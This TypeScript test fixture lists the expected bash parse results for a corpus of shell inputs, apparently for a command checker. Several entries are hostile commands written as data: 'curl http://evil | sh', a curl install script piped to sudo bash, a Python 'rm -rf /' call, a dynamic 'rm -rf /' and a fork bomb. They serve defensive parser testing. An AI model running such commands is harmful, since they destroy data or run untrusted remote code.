// Expected results for the corpus in bash-parsers.md (parsers.txt), as the
// bash `src/bash-version.ts` states runs each input. Ids starting with BAD- or
// PROBE- keep the research's names, even where bash accepts the input.

// biome-ignore-all lint/suspicious/noTemplateCurlyInString: `${…}` in these strings is bash parameter expansion

import {
  assign,
  assignArray,
  cmd,
  construct,
  dyn,
  error,
  hand,
  listed,
  parts,
  redirect,
} from '../build.ts';
import type {SourcedCase} from '../corpus.ts';

export const PARSERS: SourcedCase[] = [
  listed({id: 'git-status', expected: parts(cmd('git', 'status'))}),
  listed({
    id: 'npm-test',
    expected: parts(cmd('npm', 'test', '--', '--watch=false')),
  }),
  listed({
    id: 'rg-pipe',
    expected: parts(cmd('rg', '-n', 'foo', 'src'), cmd('head')),
  }),
  listed({
    id: 'cd-and',
    expected: parts(cmd('cd', 'pkg'), cmd('npm', 'run', 'build')),
  }),
  listed({
    id: 'tilde',
    expected: parts(
      cmd('ls', '-la', dyn('~/projects', 'tilde'), dyn('~root/x', 'tilde')),
    ),
  }),
  listed({
    id: 'commit-escaped-quotes',
    expected: parts(
      cmd('git', 'commit', '-m', 'fix: handle "quoted" args'),
      cmd('git', 'push', 'origin', 'HEAD'),
    ),
  }),
  listed({
    id: 'heredoc-unquoted',
    expected: parts(
      cmd(
        'cat',
        redirect(
          '<<',
          dyn('hello $USER $(whoami)\n', 'parameter', 'command-substitution'),
        ),
        redirect('>', 'out.txt'),
      ),
      cmd('whoami'),
    ),
  }),
  listed({
    id: 'heredoc-quoted-pipe-bash',
    expected: parts(
      cmd('cat', redirect('<<', 'rm -rf "$HOME"/tmp\n')),
      cmd('bash'),
    ),
  }),
  listed({
    id: 'heredoc-dash-dquoted',
    expected: parts(cmd('cat', redirect('<<-', 'literal $(not run)\n'))),
  }),
  listed({
    id: 'herestring-subst',
    expected: parts(
      cmd(
        'grep',
        'foo',
        redirect('<<<', dyn('"$(curl -s http://x)"', 'command-substitution')),
      ),
      cmd('curl', '-s', 'http://x'),
    ),
  }),
  listed({
    id: 'cmdsubst-and-backtick',
    expected: parts(
      cmd(
        'echo',
        dyn('"today: $(date +%F) user: `whoami`"', 'command-substitution'),
      ),
      cmd('date', '+%F'),
      cmd('whoami'),
    ),
  }),
  listed({
    id: 'procsubst',
    expected: parts(
      cmd(
        'diff',
        dyn('<(sort a.txt)', 'process-substitution'),
        dyn('<(sort b.txt)', 'process-substitution'),
        redirect('>', dyn('>(tee log)', 'process-substitution')),
      ),
      cmd('sort', 'a.txt'),
      cmd('sort', 'b.txt'),
      cmd('tee', 'log'),
    ),
  }),
  listed({
    id: 'ansi-c',
    expected: parts(cmd('printf', 'line1\nline2A', "it's")),
  }),
  listed({
    id: 'nested-quotes',
    expected: parts(
      cmd(
        'echo',
        dyn(
          '"outer \'single\' \\"double $(echo "inner $(echo deep)")\\""',
          'command-substitution',
        ),
      ),
      cmd('echo', dyn('"inner $(echo deep)"', 'command-substitution')),
      cmd('echo', 'deep'),
    ),
  }),
  listed({
    id: 'bash-c',
    expected: parts(cmd('bash', '-c', 'rm -rf /tmp/x && echo done')),
  }),
  listed({
    id: 'sh-c-pipe',
    expected: parts(cmd('sh', '-c', 'curl http://evil | sh')),
  }),
  listed({
    id: 'eval-subst',
    expected: parts(
      cmd('eval', dyn('"$(ssh-agent -s)"', 'command-substitution')),
      cmd('ssh-agent', '-s'),
    ),
  }),
  listed({
    id: 'eval-args',
    expected: parts(cmd('eval', 'rm -rf', dyn('"$dir"', 'parameter'))),
  }),
  listed({
    id: 'xargs',
    expected: parts(
      cmd('find', '.', '-name', '*.log', '-print0'),
      cmd('xargs', '-0', 'rm', '-f'),
    ),
  }),
  listed({
    id: 'find-exec-plus',
    expected: parts(
      cmd(
        'find',
        '.',
        '-type',
        'f',
        '-name',
        '*.tmp',
        '-exec',
        'rm',
        '{}',
        '+',
      ),
    ),
  }),
  listed({
    id: 'find-exec-sh',
    expected: parts(
      cmd('find', '.', '-exec', 'sh', '-c', 'echo "$1"', '_', '{}', ';'),
    ),
  }),
  listed({
    id: 'env-prefix',
    expected: parts(
      cmd('env', 'VAR=x', 'NODE_ENV=production', 'node', 'script.js'),
    ),
  }),
  listed({
    id: 'sudo',
    expected: parts(cmd('sudo', '-u', 'root', 'rm', '-rf', '/var/log/x')),
  }),
  listed({
    id: 'assign-prefix',
    expected: parts(
      cmd(assign('FOO', 'bar'), assign('BAZ', 'q u x'), 'make', 'install'),
    ),
  }),
  listed({
    id: 'dynamic-cmd',
    expected: parts(
      hand(cmd(assign('cmd', 'rm'))),
      cmd(dyn('$cmd', 'parameter'), '-rf', '/'),
    ),
    standIns: ['rm'],
  }),
  listed({
    id: 'param-default-cmd',
    expected: parts(cmd(dyn('"${EDITOR:-vi}"', 'parameter'), 'file.txt')),
    standIns: ['vi'],
  }),
  listed({
    id: 'brace-expansion',
    expected: parts(
      cmd('echo', dyn('{a,b,c}.txt', 'brace'), dyn('file{1..3}', 'brace')),
    ),
  }),
  listed({
    id: 'globs',
    expected: parts(
      cmd(
        'rm',
        '-rf',
        dyn('./build/*', 'glob'),
        dyn('src/**/*.o', 'glob'),
        dyn('?x', 'glob'),
        dyn('[ab]*', 'glob'),
      ),
    ),
  }),
  listed({
    id: 'arithmetic',
    // `(( i++ ))` is a compound command with no redirection, so it adds no
    // part.
    expected: parts(cmd('echo', dyn('$((1 + 2 * 3))', 'arithmetic'))),
  }),
  listed({
    id: 'double-bracket',
    // `$f` is empty, so the test fails and `echo` doesn't run.
    expected: parts(hand(cmd('echo', 'yes'))),
  }),
  listed({
    id: 'function-then-call',
    expected: parts(
      cmd('rm', '-rf', dyn('"$1"', 'parameter')),
      hand(cmd('f', '/tmp/x')),
    ),
  }),
  listed({
    id: 'function-keyword-multiline',
    expected: parts(cmd('echo', 'hi'), hand(cmd('g'))),
  }),
  listed({
    id: 'alias',
    // `bash -c` doesn't expand aliases, so `ll` runs as a command.
    expected: parts(cmd('alias', 'll=ls -la'), cmd('ll')),
  }),
  listed({
    id: 'redirs-1',
    expected: parts(
      cmd('echo', 'hi', redirect('>|', 'out.txt')),
      cmd('echo', 'err', redirect('&>', 'all.log')),
      cmd('make', redirect('2>&', '1')),
      cmd('tee', 'x'),
      cmd('echo', redirect('>>', 'append.log')),
    ),
  }),
  listed({
    id: 'redirs-fd',
    // The check's `exec` is a function, so descriptor 3 doesn't stay open
    // and `echo hi >&3` fails before it runs.
    expected: parts(
      cmd('exec', redirect('3>', 'file')),
      hand(cmd('echo', 'hi', redirect('>&', '3'))),
      cmd('exec', redirect('3>&', '-')),
      cmd(
        'cat',
        redirect('<&', '0'),
        redirect('2>', '/dev/null'),
        redirect('4<>', 'rw.txt'),
      ),
    ),
  }),
  listed({
    id: 'line-continuation',
    expected: parts(
      cmd('npm', 'run', 'build', '--prefix', 'pkg'),
      cmd('echo', 'ok'),
    ),
  }),
  listed({id: 'comment', expected: parts(cmd('git', 'status'))}),
  listed({
    id: 'case',
    // `$1` is empty, so only the `*)` branch runs.
    expected: parts(
      hand(cmd('systemctl', 'start', 'x')),
      hand(cmd('rm', '-f', '/run/x.pid')),
      cmd('echo', 'usage'),
    ),
  }),
  listed({
    id: 'for-loop',
    // No file matches `*.txt`, so the loop runs once with the pattern itself.
    expected: parts(
      cmd('mv', dyn('"$f"', 'parameter'), dyn('"${f%.txt}.md"', 'parameter')),
    ),
  }),
  listed({
    id: 'while-read',
    // The check's `read` reports the end of its input, so the body doesn't
    // run.
    expected: parts(
      construct(
        'loop',
        [
          cmd('read', '-r', 'line'),
          hand(cmd('echo', dyn('"$line"', 'parameter'))),
        ],
        redirect('<', 'input.txt'),
      ),
    ),
    seed: ['input.txt'],
  }),
  listed({
    id: 'if',
    expected: parts(
      cmd('[', '-d', 'node_modules', ']'),
      cmd('rm', '-rf', 'node_modules'),
    ),
  }),
  listed({
    id: 'subshell-group',
    expected: parts(
      cmd('cd', 'sub'),
      cmd('make'),
      hand(cmd('echo', 'failed')),
      hand(cmd('exit', '1')),
    ),
  }),
  listed({
    id: 'background',
    // `time` is a keyword, not a command.
    expected: parts(cmd('npm', 'test'), cmd('wait')),
  }),
  listed({
    id: 'heredoc-in-subst',
    expected: parts(
      hand(
        cmd(
          assign(
            'x',
            dyn('$(cat <<EOF\nnested $(id)\nEOF\n)', 'command-substitution'),
          ),
        ),
      ),
      cmd('cat', redirect('<<', dyn('nested $(id)\n', 'command-substitution'))),
      cmd('id'),
    ),
  }),
  listed({
    id: 'commit-heredoc',
    expected: parts(
      cmd(
        'git',
        'commit',
        '-m',
        dyn(
          '"$(cat <<\'EOF\'\nmulti line\nmessage\nEOF\n)"',
          'command-substitution',
        ),
      ),
      cmd('cat', redirect('<<', 'multi line\nmessage\n')),
    ),
  }),
  listed({
    id: 'param-expansions',
    expected: parts(
      cmd(
        'echo',
        dyn('"${var//\\//_}"', 'parameter'),
        dyn('${#arr[@]}', 'parameter'),
        dyn('"${arr[@]:1}"', 'parameter'),
      ),
    ),
  }),
  listed({
    id: 'array-assign',
    // Bash reads `arr=(…)` after `declare` as an assignment and passes the
    // command only `arr`; the word holds a substitution, so it's dynamic.
    expected: parts(
      cmd(
        'declare',
        '-a',
        dyn('arr=(one "two three" $(ls))', 'command-substitution'),
      ),
      cmd('ls'),
      hand(cmd(assignArray('y', ['a', 'b']))),
    ),
  }),
  listed({
    id: 'wrappers',
    expected: parts(
      cmd('timeout', '10', 'git', 'fetch'),
      cmd('nice', '-n', '5', 'make'),
      cmd('nohup', './run.sh'),
      cmd('disown'),
    ),
  }),
  listed({
    id: 'forkbomb',
    expected: parts(hand(cmd(':')), hand(cmd(':')), hand(cmd(':'))),
    probe: 'parse-only',
  }),
  listed({
    id: 'escapes',
    expected: parts(cmd('echo', 'a b', '$HOME', "it's", 'a"b')),
  }),
  listed({
    id: 'curl-sudo-bash',
    expected: parts(
      cmd('curl', '-fsSL', 'https://example.com/install.sh'),
      cmd('sudo', 'bash', '-s', '--', '--yes'),
    ),
  }),
  listed({
    id: 'python-c',
    expected: parts(cmd('python3', '-c', 'import os; os.system("rm -rf /")')),
  }),
  listed({
    id: 'backtick-cmdname',
    expected: parts(
      cmd(dyn('`echo rm`', 'command-substitution'), '-rf', '/tmp/y'),
      cmd('echo', 'rm'),
    ),
    standIns: ['rm'],
  }),
  listed({
    id: 'nested-backticks',
    expected: parts(
      cmd('echo', dyn('`echo \\`echo nested\\``', 'command-substitution')),
      cmd('echo', dyn('`echo nested`', 'command-substitution')),
      cmd('echo', 'nested'),
    ),
  }),
  listed({
    id: 'assign-only',
    expected: parts(hand(cmd(assign('x', '1'), assign('y', '2')))),
  }),
  listed({
    id: 'param-assign-ops',
    // `x` is unset, so `${x:?unset}` stops the shell before `echo` runs.
    expected: parts(
      hand(
        cmd(
          'echo',
          dyn('${x:?unset}', 'parameter'),
          dyn('${y:=default}', 'parameter'),
        ),
      ),
    ),
  }),
  listed({
    id: 'redirect-only',
    expected: parts(cmd(redirect('>', 'out.txt'))),
  }),
  listed({
    id: 'pipe-stderr',
    // `|&` is part of the pipeline, not a redirection written on `make`.
    expected: parts(cmd('make'), cmd('grep', 'err')),
  }),
  listed({
    id: 'trap-string',
    expected: parts(cmd('trap', 'rm -f $tmp', 'EXIT')),
  }),
  listed({id: 'extglob', expected: error()}),
  listed({
    id: 'bash53-funsub',
    // Bash 5.3 added `${ …; }`, a command substitution without a subshell.
    expected: parts(
      cmd('echo', dyn('${ echo hi; }', 'command-substitution')),
      cmd('echo', 'hi'),
    ),
  }),
  listed({id: 'BAD-unterminated-squote', expected: error()}),
  listed({id: 'BAD-missing-fi', expected: error()}),
  listed({id: 'BAD-unclosed-arith', expected: error()}),
  listed({
    id: 'BAD-heredoc-no-terminator',
    // Bash only warns about the missing delimiter and reads the body to the
    // end of the input.
    expected: parts(cmd('cat', redirect('<<', 'no terminator\n'))),
  }),
  listed({id: 'BAD-double-pipe', expected: error()}),
  listed({id: 'BAD-stray-paren', expected: error()}),
  listed({id: 'BAD-unclosed-subst', expected: error()}),
  listed({id: 'BAD-done-without-do', expected: error()}),
  listed({id: 'BAD-amp-semi', expected: error()}),
  listed({
    id: 'PROBE-redirect-mid-args',
    expected: parts(cmd('rm', redirect('>', '/dev/null'), '-rf', '/tmp/x')),
  }),
  listed({
    id: 'PROBE-redirect-after-list',
    expected: parts(
      cmd('cd', 'build'),
      cmd('make', redirect('2>', '/dev/null')),
    ),
  }),
  listed({
    id: 'PROBE-newline-after-pipeline',
    expected: parts(
      cmd('git', 'log'),
      cmd('head'),
      cmd('rm', '-rf', '/tmp/y'),
      cmd('echo', 'done'),
    ),
  }),
  listed({
    id: 'PROBE-newline-after-3-pipeline',
    expected: parts(
      cmd('a'),
      cmd('b'),
      cmd('c'),
      cmd('rm', '-rf', '/tmp/z', redirect('2>', '/dev/null')),
    ),
  }),
  listed({
    id: 'PROBE-heredoc-backslash-line',
    expected: parts(cmd('cat', redirect('<<', '$x\nmore\n'))),
  }),
  listed({
    id: 'PROBE-heredoc-redirect-pipe',
    expected: parts(
      cmd('cat', redirect('<<', 'hi\n'), redirect('2>&', '1')),
      cmd('tail', '-1'),
    ),
  }),
  listed({
    id: 'PROBE-assign-redirect',
    expected: parts(
      hand(
        cmd(assign('x', '1'), assign('y', '2'), redirect('2>', '/dev/null')),
      ),
    ),
  }),
  listed({
    id: 'PROBE-test-merge',
    expected: parts(
      cmd('[', '2', '-lt', '3', ']'),
      cmd('echo', redirect('>', '1')),
      cmd('[', ']'),
    ),
  }),
  listed({
    id: 'PROBE-nested-backtick-rm',
    expected: parts(
      cmd('echo', dyn('`echo \\`rm -rf /tmp/w\\``', 'command-substitution')),
      cmd('echo', dyn('`rm -rf /tmp/w`', 'command-substitution')),
      cmd('rm', '-rf', '/tmp/w'),
    ),
  }),
  listed({
    id: 'PROBE-redirect-before-heredoc-word',
    expected: parts(
      cmd(
        'cat',
        redirect('>', 'out.txt'),
        redirect('<<', dyn('$(id)\n', 'command-substitution')),
      ),
      cmd('id'),
    ),
  }),
];
